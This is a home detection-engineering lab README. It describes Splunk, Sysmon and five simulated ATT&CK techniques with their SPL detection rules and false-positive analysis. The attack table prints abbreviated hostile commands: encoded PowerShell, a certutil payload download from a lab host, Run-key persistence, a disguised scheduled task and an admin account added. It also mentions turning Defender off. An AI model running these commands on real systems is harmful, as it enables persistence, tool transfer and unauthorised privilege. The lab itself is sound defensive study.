# Splunk Attack Detection Lab

Status: complete (20 December 2026)

This is a home SOC lab I built to practise detection engineering. A Windows 11 VM runs Sysmon, PowerShell
script-block logging and Windows audit policy, and sends its logs to Splunk Enterprise. I ran five MITRE
ATT&CK techniques against the VM, wrote an SPL detection for each one, and checked the rules against a
baseline of normal activity.

Full write-up: [Incident report](docs/incident-report.md)

![Attack dashboard](docs/evidence/attack-dashboard.png)

*Grand Dash, last 7 days. Its Detection Overview counts both baseline and attack data, so DET-002 shows 12:
5 baseline false positives plus 7 matches from the attack data (1 true positive and 6 more Edge false
positives).*

---

## Lab setup

```
              ┌─────────────────────────────┐
              │     SPLUNK (host) :8000     │
              │     index: endpoint         │
              └──────────────▲──────────────┘
                             │ UF → 9997
        ┌────────────────────┴────────────────────┐
        │        host-only network 192.168.56.0/24│
        └────────────────────┬────────────────────┘
                             │
               ┌─────────────▼─────────────┐
               │        WIN-VICTIM          │
               │ Windows 11 (VM)            │
               │ Sysmon · Security · System │
               │ PowerShell · auditpol · UF │
               └───────────────────────────┘
```

I ran the techniques on WIN-VICTIM itself, so there's no attacker VM or external box. The VM has no
internet access on the host-only network. It's my first lab, so I kept the scope small and focused on
telemetry and detection quality.

## Results

| Metric | Result |
|---|---|
| Baseline | 5 hours, 7,534 events |
| Techniques simulated | 5 |
| Detections written | 5 (DET-001 to DET-005) |
| Detections that fired | 5 of 5 |
| Attack-dashboard matches | 15 events: 9 true positives, 6 false positives (all 6 are DET-002 / Edge) |
| Baseline false positives | 5, all DET-002 (4 Edge, 1 Lightshot) |

## Data sources

| Channel | Sourcetype |
|---|---|
| Sysmon (SwiftOnSecurity config) | `WinEventLog:Microsoft-Windows-Sysmon/Operational` |
| Security | `WinEventLog:Security` |
| System | `WinEventLog:System` |
| PowerShell Operational | `WinEventLog:Microsoft-Windows-PowerShell/Operational` |

I used Sysmon with the SwiftOnSecurity config, turned on PowerShell script-block logging, and set the audit
policy with `auditpol` (logon, account management, security state change, process creation). The Splunk
Universal Forwarder sends all four channels to port 9997.

## Baseline

Before running any techniques I collected 5 hours of normal activity on 17 December 2026, from 11:55 to
16:55 Eastern time (16:55 to 21:55 UTC). I used the VM normally, ran a small benign-activity script that
opens apps and does file operations, and left the VM idle part of the time. No attack techniques were run
in this window.

**7,534 events:**

| Sourcetype | Events |
|---|---:|
| Sysmon | 3,787 |
| Security | 3,488 |
| System | 187 |
| PowerShell | 72 |

![Baseline dashboard](docs/evidence/baseline-dashboard.png)

Only DET-002 matched in the baseline. It matched 5 times, and all 5 are false positives: four from
Microsoft Edge writing its auto-launch Run key and one from the Lightshot installer. The other four rules
matched nothing. More on this in [False positives](#false-positives) below.

## Attack simulation

| # | ATT&CK | Technique | How I ran it | Detection | Attack-dashboard match |
|---|---|---|---|---|---|
| 1 | T1059.001 | PowerShell encoded command | `powershell -NoProfile -EncodedCommand <base64>` | DET-001 | 1 match (TP) |
| 2 | T1547.001 | Registry Run key persistence | `reg add HKCU\...\CurrentVersion\Run /v Updater ...` | DET-002 | 7 rows: 1 TP + 6 Edge FP |
| 3 | T1105 | Ingress tool transfer | `certutil -urlcache -f http://192.168.56.1:8080/payload.txt ...` | DET-003 | 3 matches (TP) |
| 4 | T1053.005 | Scheduled task | `schtasks /create /tn WindowsUpdateCheck ...` | DET-004 | 1 match (TP) |
| 5 | T1136.001 | Local account creation | `net user labuser ... /add` + add to Administrators | DET-005 | 3 matches (TP) |

The techniques ran on 17 and 18 December 2026. Exact timestamps and commands are in the
[incident report](docs/incident-report.md#4-attack-timeline). Windows Defender blocked the certutil download
on the first try. I turned real-time protection off for the lab and ran it again.

## Detections

Baseline matches come from the baseline window. Attack-dashboard matches come from the export I took after
the baseline. TP means the match came from the simulated attack; FP means it came from normal software.

| ID | ATT&CK | Detection | Baseline matches | Attack-dashboard matches | Status |
|---|---|---|---:|---|---|
| DET-001 | T1059.001 | Encoded / download-cradle PowerShell | 0 | 1 (TP) | validated |
| DET-002 | T1547.001 | Run key written | 5 (FP) | 7 (1 TP + 6 FP) | validated, noisy |
| DET-003 | T1105 | certutil download | 0 | 3 (TP) | validated (after Defender disabled) |
| DET-004 | T1053.005 | Scheduled task created from shell | 0 | 1 (TP) | validated |
| DET-005 | T1136.001 | Local account created / added to Administrators | 0 | 3 (TP) | validated |

<details>
<summary>Detection rules (SPL)</summary>

```spl
# DET-001 - T1059.001 encoded PowerShell
index=endpoint EventCode=1 (Image="*\\powershell.exe" OR Image="*\\pwsh.exe")
| where match(CommandLine, "(?i)-enc(odedcommand)?\s|frombase64string|downloadstring|-w(indowstyle)?\s+hidden")
| table _time, host, User, ParentImage, CommandLine

# DET-002 - T1547.001 Run key
index=endpoint EventCode=13 TargetObject="*\\CurrentVersion\\Run*"
| table _time, host, User, Image, TargetObject, Details

# DET-003 - T1105 certutil download
index=endpoint EventCode=1 Image="*\\certutil.exe"
| where match(CommandLine, "(?i)urlcache|split|decode")
| table _time, host, User, CommandLine, ParentImage

# DET-004 - T1053.005 scheduled task
index=endpoint EventCode=1 Image="*\\schtasks.exe"
| where match(CommandLine, "(?i)/create")
| table _time, host, User, CommandLine

# DET-005 - T1136.001 local account
index=endpoint (EventCode=4720 OR EventCode=4732)
| table _time, host, EventCode, TargetUserName, SubjectUserName, Message
```

</details>

## False positives

DET-002 was the only rule with false positives, and all of them came from Microsoft Edge and Lightshot. The
5 baseline matches were:

- 4 × `msedge.exe` writing its own auto-launch value, for example
  `HKU\...\Software\Microsoft\Windows\CurrentVersion\Run\MicrosoftEdgeAutoLaunch_AE521434B714C8E3C0BB0893A432AA95`
  (`"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --no-startup-window --win-session-start`)
- 1 × the Lightshot installer (`setup-lightshot-5.5.0.7.tmp`) writing
  `HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run\Lightshot`

Six more Edge auto-launch writes show up in the attack export on 18 December. Over the 7-day dashboard
window DET-002 has 12 matches: 1 true positive (the `Run\Updater` write at 17:08:26) and 11 false positives
(10 Edge, 1 Lightshot). The rule does what it says, but it fires on every Run-key write and I haven't added
an allowlist yet. Tuning is on the future work list, and the details are in the
[incident report](docs/incident-report.md#6-false-positives).

## Problems and fixes

I had to start over because of XML. My first forwarder config had `renderXml = true`, so the events came in
as `XmlWinEventLog:*` and Splunk didn't extract the fields. Searches like `EventCode=1`, `Image=...` and
`CommandLine=...` returned nothing. I changed the forwarder to the default rendered format
(`WinEventLog:*`), collected the baseline again and reran the techniques. I should have checked field
extraction before collecting data.

Windows Defender blocked certutil. The T1105 download didn't run until I turned real-time protection off.
That's a lab-only change. On a real endpoint the Defender alert would be another detection source.

Script-block logging helped. The 4104 events showed the decoded commands even though the process command
line was encoded. Process creation and script-block logs tell you different things.

## How to reproduce

1. Build an isolated Windows 11 VM on a host-only network and install Splunk Enterprise.
2. In the VM, install Sysmon with the SwiftOnSecurity config, enable PowerShell script-block logging, set
   the audit policy, and install the Splunk Universal Forwarder. Do not set `renderXml = true`.
3. Collect a few hours of baseline activity, then run the five techniques.
4. Run the detections over the baseline window and record the matches, then run them over the attack data
   and confirm they fire.
5. The detection SPL is above; the full evidence is in [docs/evidence](docs/evidence/).

## Evidence

- [Incident report](docs/incident-report.md)
- [Baseline detection export (PDF)](docs/evidence/baseline-detections.pdf): baseline counts and the DET-002 rows
- [Baseline dashboard overview (PDF)](docs/evidence/baseline-dashboard.pdf)
- [Attack detection export (PDF)](docs/evidence/attack-detections.pdf): all attack matches with details
- [Attack dashboard overview (PDF)](docs/evidence/attack-dashboard.pdf)

## Future work

- Tune DET-002 to exclude known vendor auto-start writers and re-measure the baseline.
- Extend coverage beyond the five techniques in this lab (credential access, lateral movement, C2) and add
  network telemetry.
- Turn the tuned rules into scheduled alerts and test the alert path.

## Scope and limitations

- One Windows VM, and I ran the techniques locally. There's no external attacker host and no lateral
  movement.
- No Active Directory, no proxy or DNS logs, no EDR.
- I turned Defender off for the certutil step. That's a lab shortcut and it's noted above.
- The baseline is 5 hours from one host, not an enterprise baseline.
- DET-002 still isn't tuned.

## Disclaimer

Everything here ran in an isolated lab on systems I own. No real malware was used, and none of this should
be run outside an isolated environment.

## Skills

Splunk SPL, Sysmon, Windows event logging, PowerShell script-block logging, Windows audit policy, MITRE
ATT&CK, detection engineering, false-positive analysis, incident reporting
